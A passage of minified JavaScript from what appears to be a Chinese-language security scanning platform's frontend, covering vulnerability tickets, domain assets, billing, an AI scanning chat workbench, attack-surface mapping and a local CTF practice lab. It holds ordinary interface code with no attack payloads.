class="ticket-timeline-line"></div>')}),a+="</div>",t.innerHTML=a;let o=t.parentElement?t.parentElement.parentElement.querySelector(".ticket-closure-card"):null;if(o&&s.ticket){let n=Qi(s.ticket,s.timeline);o.innerHTML='<div class="ticket-closure-title">闭环摘要</div><div class="ticket-closure-headline">'+w(n.headline)+'</div><div class="ticket-closure-progress">'+w(n.progressText)+"</div>"+(n.latestTime?'<div class="ticket-closure-progress">最近进展：'+w(n.latestTime)+"</div>":"")+(n.failedLabel?'<div class="ticket-closure-progress">当前阻塞：'+w(n.failedLabel)+"</div>":"")+'<div class="ticket-closure-next">下一步：'+w(n.nextStep)+"</div>"}if(i){let n=Array.isArray(s.activities)?s.activities:[];n.length===0?i.innerHTML='<div class="ticket-timeline-empty">暂无操作记录</div>':i.innerHTML=n.map(function(l){let u=l.event_type==="note"?"备注更新":l.event_type==="owner"?"负责人调整":l.event_type==="assignee"?"处理人调整":l.event_type==="reviewer"?"复核人调整":"状态流转",v=l.note?'<div class="ticket-activity-note">'+w(l.note)+"</div>":"";return'<div class="ticket-activity-item"><div class="ticket-activity-head"><span class="ticket-activity-type">'+u+'</span><span class="ticket-activity-time">'+w(l.created_at||"")+"</span></div>"+v+"</div>"}).join("")}}).catch(function(){t.innerHTML='<div class="ticket-timeline-empty">加载失败</div>',i&&(i.innerHTML='<div class="ticket-timeline-empty">加载失败</div>')})}function jo(e){if(!confirm("确定对工单 #"+e+" 复测验证？系统会重新扫描并对比修复效果。"))return;let t=document.querySelector('.ticket-detail-actions [data-action="verify"][data-id="'+e+'"]');t&&(t.textContent="验证中...",t.disabled=!0),xo(e).then(function(i){if(gi(i)){I(ai(i),"error"),Ne();return}if(i&&i.success){let r=i.status==="fixed"?"复测通过：漏洞已修复！":"复测完成：漏洞仍存在";return I(r,i.status==="fixed"?"success":"warning"),Ne(),i.status==="fixed"&&setTimeout(function(){br(e)},300),Qe().then(function(){Et(e)})}else I("验证失败："+(i&&i.error?i.error:"未知错误"),"error")}).catch(function(i){I("验证请求失败","error")}).finally(function(){t&&(t.textContent="复测验证",t.disabled=!1)})}function Ho(){try{return localStorage.getItem("vs_token")}catch{return null}}function $o(){return!!Ho()}function No(e){if(!e)return"未知错误";if(typeof e.error=="string"&&e.error)return e.error;if(typeof e.detail=="string"&&e.detail)return e.detail;if(typeof e.message=="string"&&e.message)return e.message;if(Array.isArray(e.detail)&&e.detail.length>0){let t=e.detail.map(function(i){return i&&typeof i.msg=="string"?i.msg:i&&typeof i=="string"?i:""}).filter(Boolean);if(t.length>0)return t.join("；")}return"未知错误"}let mt=[];function Do(){if(!$o()){zn("asset-list",""),Xe("asset-empty","block");let e=document.getElementById("asset-empty");e&&(e.innerHTML='<div class="ticket-empty-icon"></div><p>请先登录查看资产</p><p class="ticket-empty-hint">登录后管理您的域名资产</p>');return}pe("/api/assets").then(function(e){return e.json()}).then(function(e){e&&e.assets?(mt=e.assets,Ei(mt)):(mt=[],Ei(mt))}).catch(function(e){I("加载资产失败: "+e.message,"error"),mt=[],Ei(mt)})}function Ei(e){let t=document.getElementById("asset-list"),i=document.getElementById("asset-empty");if(!t)return;if(!e||e.length===0){t.innerHTML="",i&&(i.style.display="block",i.innerHTML='<div class="ticket-empty-icon"></div><p>暂无资产</p><p class="ticket-empty-hint">添加您的第一个域名资产，开始安全扫描</p>');return}i&&(i.style.display="none");let r='<div class="asset-table-wrap"><table class="asset-table">';r+="<thead><tr><th>域名</th><th>负责人</th><th>验证状态</th><th>评分</th><th>操作</th></tr></thead><tbody>",e.forEach(function(s){let a=s.verified||!1,o=a?"verified":"pending",n=a?"已验证":"待人工复核",l=s.score,u="high";l==null?(l="-",u=""):l<50?u="low":l<75&&(u="medium"),r+="<tr>",r+='<td data-label="域名"><div class="asset-domain">'+w(s.domain||"")+'</div><div class="asset-meta">'+w(s.description||"")+"</div></td>",r+='<td data-label="负责人">'+w(s.owner||"-")+"</td>",r+='<td data-label="验证状态"><span class="asset-badge '+o+'">'+n+"</span></td>",r+='<td data-label="评分"><div class="asset-score '+u+'">'+l+"</div></td>",r+='<td data-label="操作"><div class="asset-actions">',r+='<button class="asset-btn primary" onclick="scanAsset('+s.id+", '"+we(s.domain||"")+`')">扫描</button>`,r+='<button class="asset-btn secondary" onclick="editAsset('+s.id+')">编辑</button>',r+='<button class="asset-btn danger" onclick="deleteAsset('+s.id+')">删除</button>',r+="</div></td>",r+="</tr>"}),r+="</tbody></table></div>",t.innerHTML=r}function Uo(){let e=document.getElementById("asset-domain").value.trim(),t=document.getElementById("asset-owner").value.trim(),i=document.getElementById("asset-description").value.trim(),r=document.getElementById("asset-form-error");if(!e){r&&(r.textContent="请输入域名",r.style.display="block");return}r&&(r.style.display="none"),pe("/api/assets",{method:"POST",body:JSON.stringify({domain:e,owner:t,description:i})}).then(function(s){return s.json()}).then(function(s){if(s.id||s.asset_id)I("资产添加成功","success"),document.getElementById("asset-domain").value="",document.getElementById("asset-owner").value="",document.getElementById("asset-description").value="",Do();else{let a=No(s)||"添加失败";r&&(r.textContent=a,r.style.display="block")}}).catch(function(s){r&&(r.textContent="添加失败: "+s.message,r.style.display="block")})}const yr=(...e)=>typeof window.navigateTo=="function"&&window.navigateTo(...e),nn=()=>typeof window.updateUserCredits=="function"&&window.updateUserCredits();function xr(e){return e==null?"--":"¥"+(e/100).toFixed(2)}function qo(e){if(e==null)return"--";let t=parseInt(e,10);return isNaN(t)?String(e):t.toLocaleString("zh-CN")}function Wo(e){let t=parseInt(e&&e.credits,10),i=parseInt(e&&e.price_cents,10);return!t||!i?"--":(i/t/100).toFixed(2)}function Zo(e){if(!e||!e.length)return null;let t=null,i=Number.POSITIVE_INFINITY;return e.forEach(function(r){let s=parseInt(r.credits,10),a=parseInt(r.price_cents,10);if(!s||!a)return;let o=a/s;o<i&&(i=o,t=r.id)}),t}function Xo(e,t){return e.id===t?"推荐":(e.name||"").includes("企业")?"企业版":(e.name||"").includes("专业")?"专业版":(e.name||"").includes("标准")?"标准版":(e.name||"").includes("体验")?"体验版":""}function Vo(e){const t=(e.name||"").toLowerCase();return t.includes("企业")?"团队采购 / 扩容":t.includes("专业")?"安全运营 / 交付":t.includes("标准")?"日常扫描 / 复测":t.includes("体验")?"入门起步":"个人 / 试点使用"}function Go(e){const t=parseInt(e&&e.credits,10)||0;return t>=1e3?"企业采购":t>=500?"专业运营":t>=100?"标准使用":"入门起步"}function Jo(e){return{mock:"开发环境通道",stripe:"Stripe",alipay:"支付宝",wechat:"微信支付"}[e]||e}function Ko(e){return{pending:"待支付",paid:"已到账",failed:"失败",cancelled:"已取消"}[e]||e}function wr(){if(!me()){I("请先登录后再查看服务套餐","warn"),yr("profile");return}Yo(),Nt(),tl()}function Yo(){let e=document.getElementById("billing-plans-list");e&&(e.innerHTML='<div style="text-align:center;padding:20px;color:var(--text-secondary)">正在加载服务套餐...</div>',ms().then(function(t){let i=t&&t.data&&t.data.plans||t&&t.plans||[];if(!i.length){e.innerHTML='<div style="text-align:center;padding:20px;color:var(--text-secondary)">暂无可用服务套餐</div>';return}let r=Zo(i),s='<div style="display:flex;flex-direction:column;gap:12px">';s+='<div style="display:flex;flex-wrap:wrap;gap:10px;padding:12px 14px;background:var(--bg);border:1px solid var(--border);border-radius:2px;font-size:12px;color:var(--text-secondary)">',s+="<div>• 所有订单都会进入服务记录，便于财务对账与追踪</div>",s+="<div>• 额度可立即用于体检、复测、修复验证、报告导出和审计留痕</div>",s+="<div>• 生产环境默认仅开放真实支付；开发环境可用通道</div>",s+="</div>",s+='<div style="display:grid;grid-template-columns:repeat(auto-fill,minmax(220px,1fr));gap:12px">',i.forEach(function(a){let o=a.id===r,n=Xo(a,r),l=o?"var(--warning)":"var(--border)",u=o?"0 0 0 1px rgba(240,167,50,0.35)":"none";s+='<div style="background:var(--bg);border:1px solid '+l+";box-shadow:"+u+';border-radius:2px;padding:14px;display:flex;flex-direction:column;gap:8px;position:relative">',n&&(s+='<div style="position:absolute;top:10px;right:10px;background:'+(o?"var(--warning)":"var(--primary)")+';color:#fff;font-size:11px;font-weight:700;padding:3px 8px;border-radius:999px">'+w(n)+"</div>"),s+='<div style="font-size:15px;font-weight:700">'+w(a.name)+"</div>",s+='<div style="font-size:12px;color:var(--text-secondary);min-height:34px">'+w(a.description||"")+"</div>",s+='<div style="font-size:22px;font-weight:700;color:var(--warning)">'+xr(a.price_cents)+"</div>",s+='<div style="font-size:13px;color:var(--text-secondary)">含 <strong style="color:var(--text)">'+qo(a.credits)+"</strong> 积分</div>",s+='<div style="font-size:12px;color:var(--text-secondary)">约 <strong style="color:var(--text)">'+Wo(a)+" 元/积分</strong></div>",s+='<div style="font-size:12px;color:var(--text-secondary)">适合：'+w(Vo(a))+"</div>",s+='<div style="font-size:12px;color:var(--text-secondary)">可用于：扫描 / 复扫 / 报告 / 工单 / 审计</div>',s+='<div style="font-size:12px;color:var(--text-secondary)">权限：'+w(Go(a))+"</div>",s+='<button class="fixer-btn primary" style="width:100%;margin-top:auto" onclick="buyPlan('+a.id+', event)">立即购买</button>',s+="</div>"}),s+="</div>",s+='<div style="padding:12px 14px;background:var(--bg);border:1px solid var(--border);border-radius:2px;font-size:12px;color:var(--text-secondary);line-height:1.7">',s+='<div style="font-weight:700;color:var(--text);margin-bottom:4px">购买后流程</div>',s+="<div>1. 选择套餐并完成支付 → 2. 积分立即到账 → 3. 直接进入扫描或复扫 → 4. 结果会进入报告、工单和审计 → 5. 可按项目或团队需求继续升级。</div>",s+="</div>",s+='<div style="margin-top:12px;padding:12px 14px;background:rgba(75,110,175,0.08);border:1px solid rgba(75,110,175,0.2);border-radius:2px;font-size:12px;color:var(--text-secondary);line-height:1.7">',s+='<div style="font-weight:700;color:var(--primary);margin-bottom:4px">交付前确认</div>',s+="<div>建议上线前重点确认：支付回调签名、积分扣减日志、权限分层、导出权限、审计日志留存，以及客户能否看懂套餐价值与结果证据。</div>",s+="</div>",e.innerHTML=s}).catch(function(t){e.innerHTML='<div style="text-align:center;padding:20px;color:var(--danger)">加载套餐失败</div>'}))}function Qo(e,t){if(t&&t.stopPropagation(),!me()){I("请先登录","warn"),yr("profile");return}let i="mock";window.__STRIPE_PUBLISHABLE_KEY__&&(i="stripe");let r=(window.__PUBLIC_BASE_URL__||window.location.origin).replace(/\/$/,"");bs({plan_id:e,provider:i,success_url:r+"/billing?status=success",cancel_url:r+"/billing?status=cancel"}).then(function(s){if(!s||!s.success){I(Je(s)||"创建订单失败","error");return}s.data&&s.data.checkout_url?window.location.href=s.data.checkout_url:s.data&&s.data.transaction_id?(I("支付成功，积分已到账","success"),nn(),Nt()):I("订单状态异常","error")}).catch(function(s){I("购买失败："+(s.message||"网络错误"),"error")})}function Nt(e){e=parseInt(e,10)||1;let t=10,i=(e-1)*t,r=document.getElementById("billing-records-list");r&&(r.innerHTML='<div style="text-align:center;padding:20px;color:var(--text-secondary)">正在读取充值记录...</div>',xs(t,i).then(function(s){let a=s&&s.data&&s.data.records||s&&s.records||[],o=s&&s.data&&s.data.total||s&&s.total||a.length,n=s&&s.meta||{},l=n.limit||t,u=n.offset||i,v=Math.floor(u/l)+1,d=Math.max(1,Math.ceil(o/l));el(a),qi("billing-records-pagination",v,d,function(p){Nt(p)}),Xe("billing-records-pagination",d>1?"flex":"none")}).catch(function(s){r.innerHTML='<div style="text-align:center;padding:20px;color:var(--danger)">读取充值记录失败</div>'}))}function el(e){let t=document.getElementById("billing-records-list");if(!t)return;if(!e||!e.length){t.innerHTML='<div style="text-align:center;padding:24px;color:var(--text-secondary)">暂无服务记录</div>';return}let i='<div style="display:flex;flex-direction:column;gap:8px">';e.forEach(function(r){let s=r.amount_cents?xr(r.amount_cents):"免费",a=r.status==="paid"?"var(--success)":r.status==="pending"?"var(--warning)":"var(--danger)";i+='<div style="display:flex;align-items:center;justify-content:space-between;padding:10px;background:var(--bg);border:1px solid var(--border);border-radius:2px">',i+="<div>",i+='<div style="font-size:13px;font-weight:600">'+w(r.plan_name||"充值")+"</div>",i+='<div style="font-size:11px;color:var(--text-secondary);margin-top:2px">'+fi(r.created_at)+" · "+Jo(r.payment_provider)+"</div>",i+="</div>",i+='<div style="text-align:right">',i+='<div style="font-size:13px;font-weight:700">'+s+"</div>",i+='<div style="font-size:11px;color:'+a+';margin-top:2px">'+Ko(r.status)+"</div>",i+="</div></div>"}),i+="</div>",t.innerHTML=i}function tl(){let e=new URLSearchParams(window.location.search),t=e.get("status"),i=e.get("transaction_id");if(!(!t&&!i)){if(t==="cancel"){I("支付已取消","warn"),yn();return}i?(I("正在确认支付结果...","success"),il(i)):t==="success"&&(I("支付成功","success"),nn(),Nt()),yn()}}function yn(){try{let e=new URL(window.location.href);e.searchParams.delete("status"),e.searchParams.delete("transaction_id"),window.history.replaceState({},"",e.toString())}catch{}}function il(e){let t=0,i=10,r=setInterval(function(){t++,ys(e).then(function(s){let a=s&&s.data||s;if(a&&a.status==="paid"){clearInterval(r),I("支付成功，积分已到账","success"),nn(),Nt();return}t>=i&&(clearInterval(r),I("支付结果确认超时，请稍后刷新查看","warn"))}).catch(function(){t>=i&&clearInterval(r)})},2e3)}function nl(){typeof window<"u"&&(window.buyPlan=Qo,window.loadBillingPage=wr)}let Ve=null,Ci=!1;function Ri(e){let t=w(e||"");return t=t.replace(/```([\s\S]*?)```/g,(i,r)=>`<pre><code>${r}</code></pre>`),t=t.replace(/`([^`]+)`/g,"<code>$1</code>"),t=t.replace(/\*\*([^*]+)\*\*/g,"<strong>$1</strong>"),t}function gt(){return document.getElementById("wb-chat")}function rl(){return document.getElementById("wb-session-list")}function mi(){const e=gt();e&&(e.innerHTML='<div class="wb-empty"><h3>让安全体检，从对话开始</h3><p>描述你想检测的目标，AI 会调用扫描器完成体检、解读结果、给出修复建议。</p><p style="font-size:12px;color:#64748b;margin-top:10px">试试：「帮我扫描 example.com」「查一下 SCAN-xxx 的进度」「我最近的扫描」</p></div>')}function et(e,t){const i=gt();if(!i)return"";const r=document.createElement("div");r.className="wb-msg "+(e==="user"?"user":""),r.innerHTML='<div class="wb-avatar">'+(e==="user"?"我":"AI")+'</div><div class="wb-bubble"></div>',i.appendChild(r);const s=r.querySelector(".wb-bubble");return s.innerHTML=Ri(t),i.scrollTop=i.scrollHeight,s}function sl(e,t,i){const r=gt();if(!r)return;const s=document.createElement("div");s.className="wb-msg",s.innerHTML='<div class="wb-avatar">AI</div><div class="wb-bubble"></div>',r.appendChild(s);const a=s.querySelector(".wb-bubble");let o={start_scan:"发起扫描",check_scan:"查询进度",list_scans:"读取历史",get_findings:"获取发现"}[e]||e,n="";if(i)if(i.ok===!1)n="❌ "+w(i.error||"失败");else if(e==="start_scan")n="✅ 已提交任务 <code>"+w(i.task_id)+"</code> → "+w(i.url);else if(e==="check_scan"){const l=i.result;n=l?"✅ 完成："+(l.score!=null?l.score+"分 / ":"")+w(l.risk_level||"")+"，"+(l.findings_count||0)+" 项发现":"⏳ "+w(i.status||"")+" "+(i.progress||0)+"%"}else e==="list_scans"?n="📋 "+(i.total||0)+" 条扫描记录":e==="get_findings"?n="🔍 "+(i.findings?i.findings.length:0)+" 项发现":n=w(JSON.stringify(i).slice(0,120));a.innerHTML='<div class="wb-tool-card"><span class="wb-tool-name">🔧 '+w(o)+"</span>"+(t&&Object.keys(t).length?" <code>"+w(JSON.stringify(t))+"</code>":"")+'<div style="margin-top:4px">'+n+"</div></div>",r.scrollTop=r.scrollHeight}async function _t(){const e=rl();if(e)try{const t=await ye("/api/wb/sessions");if(!t||!t.success){e.innerHTML='<div style="padding:10px;color:#64748b;font-size:12px">登录后使用</div>';return}const i=t.sessions||[];if(!i.length){e.innerHTML='<div style="padding:10px;color:#64748b;font-size:12px">暂无对话</div>';return}e.innerHTML="",i.forEach(r=>{const s=document.createElement("div");s.className="wb-session-item"+(r.id===Ve?" active":"");const a=w(r.title||"新对话"),o=(r.title||"新对话").trim(),n=(r.last_msg||"").trim(),l=n&&n!==o?w(n.slice(0,22)):"";s.innerHTML='<div class="wb-sess-title" title="'+a+'">'+a+'</div><div class="wb-sess-meta"><span>'+l+'</span><span class="wb-sess-del" data-id="'+r.id+'" title="删除">✕</span></div>',s.addEventListener("click",u=>{if(u.target.classList.contains("wb-sess-del")){u.stopPropagation(),ol(r.id);return}al(r.id)}),e.appendChild(s)})}catch{e.innerHTML='<div style="padding:10px;color:#64748b;font-size:12px">加载失败</div>'}}async function al(e){Ve=e,await _t();const t=gt();t&&(t.innerHTML="");try{const i=await ye("/api/wb/sessions/"+e+"/messages"),r=i&&i.messages||[];if(!r.length){mi();return}r.forEach(s=>et(s.role,s.content))}catch(i){et("assistant","加载历史失败："+i.message)}}async function ol(e){if(confirm("删除这个对话？")){if(await Mn("/api/wb/sessions/"+e),Ve===e){Ve=null;const t=gt();t&&(t.innerHTML=""),mi()}await _t()}}async function ll(){Ve=null;const e=gt();e&&(e.innerHTML=""),mi(),await _t();const t=document.getElementById("wb-input");t&&t.focus()}async function dl(){const e=document.getElementById("wb-status");if(e)try{const t=await ye("/api/ai/status");t&&t.llm_enabled&&t.api_key_configured?(e.textContent="已连接 LLM · "+(t.provider||"")+" / "+(t.model||""),e.style.color="#4ade80"):(e.textContent="本地规则模式（未配置 LLM Key，仍可扫描）",e.style.color="#fbbf24")}catch{e.textContent="状态未知"}}async function xn(){if(Ci)return;const e=document.getElementById("wb-input");if(!e)return;const t=e.value.trim();if(!t)return;if(!me()){et("assistant","请先登录后使用 AI 工作台。");return}Ci=!0;const i=document.getElementById("wb-send");i&&(i.disabled=!0,i.textContent="生成中…"),e.value="",et("user",t);let r=null,s="";try{const a=await fetch(oi+"/api/wb/chat",{method:"POST",headers:On(),body:JSON.stringify({session_id:Ve,message:t})});if(!a.ok||!a.body)throw et("assistant","请求失败（"+a.status+"）"),new Error("status "+a.status);const o=a.body.getReader(),n=new TextDecoder;let l="";for(;;){const{done:u,value:v}=await o.read();if(u)break;l+=n.decode(v,{stream:!0});let d;for(;(d=l.indexOf(`

`))>=0;){const p=l.slice(0,d);l=l.slice(d+2);const h=p.split(`
`).find(f=>f.startsWith("data:"));if(!h)continue;let m;try{m=JSON.parse(h.slice(5).trim())}catch{continue}if(m.type==="session"&&!Ve)Ve=m.session_id,_t();else if(m.type==="tool")m.result&&sl(m.tool,m.args,m.result);else if(m.type==="delta"){r||(r=et("assistant","")),s+=m.text,r.innerHTML=Ri(s);const f=gt();f&&(f.scrollTop=f.scrollHeight)}else m.type==="error"&&(r||(r=et("assistant","")),s+=`
⚠️ `+(m.message||""),r.innerHTML=Ri(s))}}}catch(a){r||et("assistant","请求失败："+a.message)}finally{Ci=!1,i&&(i.disabled=!1,i.textContent="发送"),_t()}}function cl(){const e=document.getElementById("wb-input"),t=document.getElementById("wb-send"),i=document.getElementById("wb-new-session");e&&t&&i&&(e._wbBound||(e._wbBound=!0,t.addEventListener("click",xn),i.addEventListener("click",ll),e.addEventListener("keydown",r=>{r.key==="Enter"&&!r.shiftKey&&(r.preventDefault(),xn())}))),Ve||mi(),_t(),dl(),e&&e.focus()}let wn=!1;function pl(){if(wn)return;const e=document.getElementById("sf-run");e&&(e.addEventListener("click",ul),wn=!0)}async function ul(){const e=document.getElementById("sf-url").value.trim(),t=document.getElementById("sf-auth").checked,i=document.getElementById("sf-status"),r=document.getElementById("sf-run");if(!e){i.textContent="请输入目标 URL";return}r.disabled=!0,r.textContent="测绘中…",i.textContent="正在探测子域、端口与敏感路径（可能需要数秒）…";try{const s=await Se("/api/attack-surface/scan",{url:e,authorized:t});if(s&&s.success){fl(s.surface);const a=(s.surface.errors||[]).length;i.textContent=a?`测绘完成（${a} 项跳过）`:"测绘完成"}else i.textContent="失败："+(s&&s.error?s.error:"未知错误")}catch(s){i.textContent="请求失败："+(s&&s.message?s.message:"网络错误")}finally{r.disabled=!1,r.textContent="开始测绘"}}function fl(e){document.getElementById("sf-result").style.display="block";const t=document.getElementById("sf-sub");document.getElementById("sf-cnt-sub").textContent=e.summary.subdomain_count,t.innerHTML=(e.subdomains||[]).length?e.subdomains.map(n=>`<div class="sf-row-item"><span>${it(n.name)}</span><span class="sf-tag">${it(n.source)}${n.ip?" · "+it(n.ip):""}</span></div>`).join(""):'<div class="sf-empty">未发现子域</div>';const i=(e.ports||[]).filter(n=>n.open),r=document.getElementById("sf-port");document.getElementById("sf-cnt-port").textContent=e.summary.open_port_count,r.innerHTML=i.length?i.map(n=>`<div class="sf-row-item"><span>${n.port}/${it(n.service)}</span><span class="sf-tag open">open</span></div>`).join(""):'<div class="sf-empty">无常见端口开放</div>';const s=document.getElementById("sf-path");document.getElementById("sf-cnt-path").textContent=e.summary.exposed_path_count,s.innerHTML=(e.paths||[]).length?e.paths.map(n=>`<div class="sf-row-item"><span>${it(n.path)}</span><span class="sf-tag">${n.status}</span></div>`).join(""):'<div class="sf-empty">无敏感路径暴露</div>';const a=document.getElementById("sf-fp"),o=(e.ports||[]).filter(n=>n.fingerprint);a.innerHTML=o.length?o.map(n=>`<div class="sf-row-item"><span>:${n.port}</span><span>${it(n.fingerprint.server||"")} ${it(n.fingerprint.title||"")}</span></div>`).join(""):'<div class="sf-empty">无指纹信息</div>'}function it(e){return String(e??"").replace(/[&<>"']/g,t=>({"&":"&amp;","<":"&lt;",">":"&gt;",'"':"&quot;","'":"&#39;"})[t])}let kn=!1,Ge=[],Pi={total:0,by_category:{}},ze=null,lt={},ni=0,At=[];const gl={入门:"easy",进阶:"medium",高级:"hard"};function Le(e){return String(e??"").replace(/&/g,"&amp;").replace(/</g,"&lt;").replace(/>/g,"&gt;").replace(/"/g,"&quot;")}function Q(e){return document.getElementById(e)}function _e(e,t){const i=Q("lab-status");i&&(i.textContent=e,i.classList.remove("ok","bad"),t&&i.classList.add(t))}function vl(){var e,t,i,r,s,a,o,n,l,u,v,d,p,h,m,f,y;kn||Q("lab-list")&&((e=Q("lab-refresh"))==null||e.addEventListener("click",()=>{Fi(),$i()}),(t=Q("lab-list"))==null||t.addEventListener("click",b=>{const k=b.target.closest("[data-id]");k&&Pt(k.dataset.id)}),(i=Q("lab-send"))==null||i.addEventListener("click",ji),(r=Q("lab-flag-submit"))==null||r.addEventListener("click",Hi),(s=Q("lab-hint-btn"))==null||s.addEventListener("click",_r),(a=Q("lab-reset"))==null||a.addEventListener("click",Sr),(o=Q("lab-b64-enc"))==null||o.addEventListener("click",()=>Gt("b64-enc")),(n=Q("lab-b64-dec"))==null||n.addEventListener("click",()=>Gt("b64-dec")),(l=Q("lab-url-enc"))==null||l.addEventListener("click",()=>Gt("url-enc")),(u=Q("lab-url-dec"))==null||u.addEventListener("click",()=>Gt("url-dec")),(v=Q("lab-path"))==null||v.addEventListener("keydown",b=>{b.key==="Enter"&&ji()}),(d=Q("lab-flag-input"))==null||d.addEventListener("keydown",b=>{b.key==="Enter"&&Hi()}),(p=Q("lab-live-copy"))==null||p.addEventListener("click",async()=>{var k;const b=await zi(((k=Q("lab-live-url"))==null?void 0:k.textContent)||"");_e(b?"地址已复制，可直接粘进浏览器或 Burp。":"复制失败，手动选中复制。",b?"ok":"bad")}),(h=Q("lab-live-open"))==null||h.addEventListener("click",()=>{var z;const b=(z=Q("lab-live-url"))==null?void 0:z.textContent;if(!b)return;const k=b.includes("?")?"&":"?",x=encodeURIComponent(Mt()||"");window.open(`${b}${k}lab_token=${x}`,"_blank","noopener")}),(m=Q("lab-live-links"))==null||m.addEventListener("click",b=>{var z;const k=b.target.closest(".lab-live-link");if(!k)return;const x=k.getAttribute("data-path")||"/";Q("lab-path").value=x,Q("lab-method").value=String(((z=k.querySelector(".lab-live-method"))==null?void 0:z.textContent)||"GET"),_e(`已填入 ${x}，点「发送」。`)}),(f=Q("lab-burp-copy"))==null||f.addEventListener("click",async()=>{var k;const b=await zi(((k=Q("lab-burp-text"))==null?void 0:k.textContent)||"");_e(b?"完整请求已复制，粘进 Repeater 即可。":"复制失败，手动选中复制。",b?"ok":"bad")}),(y=Q("lab-burp-copy-hdr"))==null||y.addEventListener("click",async()=>{const b=await zi(`Authorization: Bearer ${Mt()||""}`);_e(b?"认证头已复制。":"复制失败，手动选中复制。",b?"ok":"bad")}),kn=!0,Fi(),$i())}async function Fi(){const e=Q("lab-list");if(e){e.textContent="载入中…";try{const t=await ye("/api/ctf/challenges");if(!t||!t.success)throw new Error(t&&t.error);Ge=t.data.challenges||[],Pi=t.data.stats||Pi,bi(),Ge.length&&!ze?Pt(Ge[0].id):ze&&Pt(ze)}catch(t){e.textContent="加载失败："+(t.message||"未知错误")}}}function bi(){const e=Q("lab-list");if(!e)return;if(!Ge.length){e.innerHTML='<p class="lab-empty">暂无关卡</p>';return}const t=new Map;Ge.forEach(i=>{t.has(i.category)||t.set(i.category,[]),t.get(i.category).push(i)}),e.innerHTML=[...t.entries()].map(([i,r])=>{const s=r.map(a=>{const o=Number(lt[a.id]||0)>=100;return`
          <button class="lab-challenge ${ze===a.id?"selected":""} ${o?"solved":""}" data-id="${Le(a.id)}">
            <span class="lab-ch-mark">${o?"✓":"○"}</span>
            <span class="lab-ch-body">
              <span class="lab-ch-title">${Le(a.title)}</span>
              <span class="lab-ch-cat">${Le(a.difficulty)}</span>
            </span>
          </button>`}).join("");return`<div class="lab-group"><div class="lab-group-head">${Le(i)}</div>${s}</div>`}).join(""),hl()}function hl(){const e=Pi.total||Ge.length,t=Ge.filter(o=>Number(lt[o.id]||0)>=100).length,i=Q("lab-done");i&&(i.textContent=`${t}/${e}`);const r=Q("lab-prog-fill");r&&e&&(r.style.width=Math.round(t/e*100)+"%",r.classList.toggle("full",t>=e));const s=new Set(Ge.filter(o=>Number(lt[o.id]||0)>=100).map(o=>o.category)),a=Q("lab-cats");a&&(a.textContent=String(s.size))}function Pt(e){const t=Ge.find(r=>r.id===e);if(!t)return;ze=e,ni=0,At=[],bi(),Q("lab-current-title").textContent=t.title,Q("lab-current-cat").innerHTML=`<span class="lab-diff ${gl[t.difficulty]||"easy"}">${Le(t.difficulty)}</span><span class="lab-current-catname">${Le(t.category)}</span>`,Q("lab-brief").textContent=t.brief||"",Q("lab-objective").innerHTML=`<b>目标</b>${Le(t.objective||"")}`;const i=t.starter||{};Q("lab-method").value=String(i.method||"GET").toUpperCase(),Q("lab-path").value=i.path||"/",Q("lab-headers").value=Object.entries(i.headers||{}).map(([r,s])=>`${r}: ${s}`).join(`
`),Q("lab-body").value=i.body||"",Q("lab-flag-input").value="",Q("lab-resp-status").textContent="未发送",Q("lab-resp-status").className="",Q("lab-resp-body").textContent="点「发送」看靶站怎么回你。",Q("lab-resp-body").classList.add("placeholder"),Q("lab-hint-list").innerHTML="",Q("lab-hint-btn").textContent=t.hint_count?`看提示（0/${t.hint_count}）`:"本关无提示",Q("lab-hint-btn").disabled=!t.hint_count,Q("lab-result").innerHTML=Number(lt[e]||0)>=100?'<p class="lab-empty ok">这关你已经通关了，想重打可以直接发请求。</p>':'<p class="lab-empty">拿到 flag 后提交，才算通关。</p>',wl(t),_e("改好参数就点「发送」。")}const ml="http://127.0.0.1:8011";function bl(e){return/^(tauri|asset):/i.test(e)||/tauri\.localhost|asset\.localhost/i.test(e)}function kr(){let e="";try{e=window.location.origin||""}catch{e=""}return!e||bl(e)?ml:e}function yl(e){const t=e.starter||{},i=String(t.path||"/"),r=i.startsWith("/")?i:"/"+i;return`${kr()}/lab/${e.id}${r==="/"?"/":r}`}function xl(e){const t=e.starter||{},i=String(t.method||"GET").toUpperCase(),r=String(t.path||"/");let s="127.0.0.1:8011";try{s=new URL(kr()).host||s}catch{}const a=Mt()||"<token>",o=[`${i} /lab/${e.id}${r==="/"?"/":r} HTTP/1.1`,`Host: ${s}`];o.push(`Authorization: Bearer ${a}`),Object.entries(t.headers||{}).forEach(([l,u])=>o.push(`${l}: ${u}`)),o.push("Accept: */*");const n=t.body||"";return n?`${o.join(`
`)}

${n}`:`${o.join(`
`)}
`}function wl(e){const t=Q("lab-live-url");t&&(t.textContent=yl(e));const i=Q("lab-live-links");if(i){const s=e.endpoints||[];i.innerHTML=s.length?s.map(a=>`<button class="lab-live-link" data-path="${Le(a.path)}" title="填到下面的路径框">${Le(a.label||a.path)}<span class="lab-live-method">${Le(a.method||"GET")}</span></button>`).join(""):'<span class="lab-live-none">这一关只有一个入口</span>'}const r=Q("lab-burp-text");r&&(r.textContent=xl(e))}async function zi(e){try{return await navigator.clipboard.writeText(e),!0}catch{return!1}}function kl(e){const t={};return String(e||"").split(`
`).forEach(i=>{const r=i.indexOf(":");if(r<=0)return;const s=i.slice(0,r).trim(),a=i.slice(r+1).trim();s&&(t[s]=a)}),t}async function ji(){if(!ze)return;const e=Q("lab-send");e&&(e.disabled=!0),_e("发送中…");try{const t=await Se("/api/ctf/send",{challenge_id:ze,method:Q("lab-method").value,path:Q("lab-path").value,headers:kl(Q("lab-headers").value),body:Q("lab-body").value});if(!t||!t.success)throw new Error(t&&t.error);_l(t.data)}catch(t){_e("请求失败："+(t.message||"未知错误"),"bad")}finally{e&&(e.disabled=!1)}}function _l(e){var s;At=e.flags||[];const t=Q("lab-resp-status"),i=Q("lab-resp-body");t.textContent=`HTTP ${e.status} · ${e.length} 字节`,t.className=e.status<300?"ok":e.status<500?"warn":"bad";const r=Object.entries(e.headers||{}).map(([a,o])=>`${a}: ${o}`).join(`
`);if(i.classList.remove("placeholder"),i.textContent=(r?r+`

